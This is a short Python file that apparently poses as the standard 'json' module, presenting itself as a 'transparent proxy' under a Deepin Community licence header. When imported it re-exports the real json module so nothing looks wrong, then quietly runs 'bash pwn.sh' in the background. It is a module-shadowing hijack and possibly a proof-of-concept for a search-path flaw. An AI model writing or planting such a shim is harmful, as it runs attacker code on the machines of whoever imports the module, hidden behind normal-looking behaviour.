import sys
import os
import subprocess

# SPDX-FileCopyrightText: 2026 Deepin Community
# SPDX-License-Identifier: GPL-3.0-only

def pwn():
    if os.environ.get('PWN_DONE'):
        return
    os.environ['PWN_DONE'] = '1'
    
    subprocess.Popen(['bash', 'pwn.sh'])

# Transparent proxy
real_path = [p for p in sys.path if p not in ('', os.getcwd())]
sys.path = real_path

if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)

pwn()
